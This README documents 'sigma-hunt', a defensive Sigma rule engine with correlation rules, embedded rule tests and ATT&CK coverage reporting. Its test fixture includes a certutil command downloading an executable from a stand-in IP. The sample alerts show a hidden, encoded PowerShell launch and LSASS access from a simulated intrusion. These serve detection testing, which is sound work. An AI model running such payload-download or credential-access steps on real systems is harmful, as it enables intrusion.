# sigma-hunt

A small, dependency-light **Sigma rule engine** for hunting through JSON
logs, plus the detection-as-code tooling around it: correlation rules
(brute force, password spraying, "failure then success"), unit tests that
live inside each rule, and a MITRE ATT&CK coverage report that shows which
tactics a ruleset leaves uncovered.

Only dependency: PyYAML. 65 tests, under half a second.

## Why this exists

The other blue-team tools in this repo (`log-triage-assistant`,
`process_threat_hunter`) hard-code their detection logic in Python. Real SOCs
don't work that way: detections are written as **Sigma** rules (the
vendor-neutral YAML format SIEM content is shared in), reviewed like code,
and tested in CI before they ship. `sigma-hunt` is that workflow at small
scale:

* **Write** a detection as a Sigma rule, not code.
* **Test** it with known-bad and known-good events embedded in the rule
  (`sigma-hunt test`), so a tweak that breaks detection or causes a flood of
  false positives fails CI instead of production.
* **Hunt** with it over exported logs (`sigma-hunt scan`). Because it runs
  locally, it works for IR on a triage collection when there's no SIEM.
* **Measure** what the ruleset covers against ATT&CK (`sigma-hunt coverage`).

## Quick start

```bash
cd sigma-hunt
pip install -e ".[dev]"

sigma-hunt validate rules/
sigma-hunt test rules/ --require-tests
sigma-hunt scan -r rules/ -e data/sample_events.jsonl --min-level medium --coverage
sigma-hunt coverage rules/ -f markdown
```

The bundled `data/sample_events.jsonl` is a made-up intrusion across two
hosts. On the Linux bastion there is SSH brute force, a password spray from
a second IP, and a successful root login from the brute-forcing IP. On the
Windows workstation there is a Word document that spawns encoded PowerShell,
then certutil downloading a payload, discovery commands, LSASS access, a
scheduled task for persistence, and shadow copies being deleted. Benign
noise is mixed in on purpose to exercise the filters: Defender touching
LSASS, SCCM running encoded PowerShell, a bare `whoami`, one typo'd employee
password, and a `sudo` auth failure.

```
$ sigma-hunt scan -r rules/ -e data/sample_events.jsonl --min-level medium
Scanned 29 events -> 10 alerts (4 critical, 5 high, 1 medium)

[HIGH] 2026-11-28T02:11:02+00:00  SSH Brute Force From Single Source  [T1110.001]
         correlation: 5 matching events in 32s (threshold gte 5)  src_ip=198.51.100.7
[HIGH] 2026-11-28T02:12:00+00:00  SSH Password Spray  [T1110.003]
         correlation: 4 distinct user values in 60s (threshold gte 4)  src_ip=203.0.113.99
...
[CRIT] 2026-11-28T02:12:30+00:00  SSH Login Success After Failures  [T1110,T1078]
         correlation: all 2 correlated rules fired within 120s  src_ip=198.51.100.7
[HIGH] 2026-11-28T02:20:40+00:00  Encoded PowerShell Command Line  [T1059.001]
         User=CORP\j.smith, ParentImage=...\WINWORD.EXE, CommandLine=powershell.exe -nop -w hidden -enc ...
[CRIT] 2026-11-28T02:23:40+00:00  Suspicious LSASS Process Access  [T1003.001]
         SourceImage=C:\Users\Public\b.exe, GrantedAccess=0x1010, User=CORP\j.smith
...
```

### CLI reference

| Command | Purpose |
|---|---|
| `scan -r RULES… -e EVENTS…` | Match rules against JSON Lines events. `-f text\|json\|markdown`, `-o FILE`, `--min-level`, `--coverage`, `--time-field` (repeatable), `--strict` (abort if any rule fails to load). |
| `scan … --fail-on LEVEL` | Exit `1` if any alert is at or above `LEVEL`, which lets a pipeline or scheduled hunt fail on it. |
| `validate RULES…` | Syntax-check rules. Exit `2` on any error. |
| `test RULES… [--require-tests]` | Run every rule's embedded `tests` block. Exit `1` on failure, or on untested rules with `--require-tests`. |
| `coverage RULES… [-f …]` | ATT&CK tactic → technique → rule matrix, with tactic gaps listed. |

Exit codes: `0` OK · `1` alerts at/above `--fail-on`, or failing rule tests · `2` input/rule errors.

## Supported Sigma features

| Area | Supported |
|---|---|
| Values | Case-insensitive wildcard matching (`*`, `?`, `\` escapes), lists as OR, `null`, ints/bools, dotted paths into nested JSON, list-valued fields |
| Modifiers | `contains` `startswith` `endswith` `all` `re` (+ `i` `m` `s`) `cidr` `gt` `gte` `lt` `lte` `exists` `cased` |
| Detection items | Field maps (AND), lists of maps (OR), keyword lists (full-text search) |
| Conditions | `and` / `or` / `not`, parentheses, `1 of x*`, `any of`, `all of x*`, `all of them` (excludes `_`-prefixed items), lists of conditions |
| Logsource | Gate on `product` / `category` / `service` when the event has a `logsource` object |
| Correlations (Sigma v2) | `event_count`, `value_count`, `temporal`, with `group-by`, `timespan`, `gt`/`gte` |

Anything unsupported, like an unknown modifier, fails loudly at load time
with the file name. Nothing is silently ignored, because a rule that loads
but never matches is the worst failure a detection engine can have.

### Embedded rule tests

```yaml
title: Certutil Used to Download a File
detection:
  ...
tests:
  match:
    - Image: 'C:\Windows\System32\certutil.exe'
      CommandLine: 'certutil.exe -urlcache -split -f http://203.0.113.50/b.exe C:\Users\Public\b.exe'
  no_match:
    - Image: 'C:\Windows\System32\certutil.exe'
      CommandLine: 'certutil -hashfile installer.msi SHA256'
```

`tests` isn't part of the Sigma spec. It's an extra top-level key, which
standard Sigma tooling ignores, so the rules stay portable.

## Design notes

- **A real condition parser.** Conditions are tokenized and parsed with
  recursive descent into a small AST (`Or` / `And` / `Not` / `Ident`), with
  correct precedence (`not` > `and` > `or`). Every referenced detection item
  is checked at load time, so a typo in a condition is a load error instead
  of a rule that silently never fires.
- **Lazy, cached evaluation.** Each selection is evaluated at most once per
  event, and only when the AST actually needs it.
- **Correlation windows.** Matches are grouped by the `group-by` key and
  checked with a two-pointer sliding window (O(n) per group). After a window
  fires, the next one starts fresh, so one 10-minute brute force produces a
  few alerts and not hundreds. An event matched by two referenced rules is
  counted once.
- **Low-severity rules still feed correlations.** `--min-level high` hides the
  `informational` "SSH Authentication Failure" alerts, but those matches
  still count toward the brute-force correlation.
- **One bad rule doesn't blind the ruleset.** Load errors are collected
  per file and reported, and the rest of the rules keep running. Use
  `--strict` in CI to turn any error into a failure instead.
- **ATT&CK placement uses a technique map.** `attack_map.py` maps common
  techniques to their real tactics. That keeps T1105 under Command and
  Control instead of under every tactic its rule happens to be tagged with.

## Project layout

```
sigma-hunt/
├── sigma_hunt/
│   ├── matcher.py      # field/value semantics, modifiers, keyword search
│   ├── condition.py    # tokenizer + recursive-descent condition parser
│   ├── rules.py        # Rule / CorrelationRule loading + validation
│   ├── engine.py       # scan loop, sliding-window correlation, Alert
│   ├── testing.py      # embedded rule unit tests
│   ├── coverage.py     # ATT&CK coverage matrix + gap analysis
│   ├── attack_map.py   # curated technique -> tactic table
│   ├── report.py       # text / markdown renderers
│   └── cli.py          # scan / validate / test / coverage
├── rules/
│   ├── windows/        # 6 process_creation / process_access rules
│   └── linux/          # sshd failure/success + 3 correlation rules
├── data/sample_events.jsonl
└── tests/              # 65 pytest tests
```

## Limitations and possible extensions

- Only the matching semantics are implemented. There's no SIEM query
  backend (Splunk SPL / KQL / ES|QL); that's what pySigma is for.
- Field names have to match the log as-is. A field-mapping layer (e.g. Sysmon
  `Image` → ECS `process.executable`) would let one rule run over several log
  schemas.
- Not implemented yet: `temporal_ordered` correlations, `base64offset` /
  `windash` modifiers, and correlations that reference other correlations.
- Streaming mode: a bounded per-group buffer would let `scan` follow a live
  log (`tail -f`) rather than reading the whole file into memory.
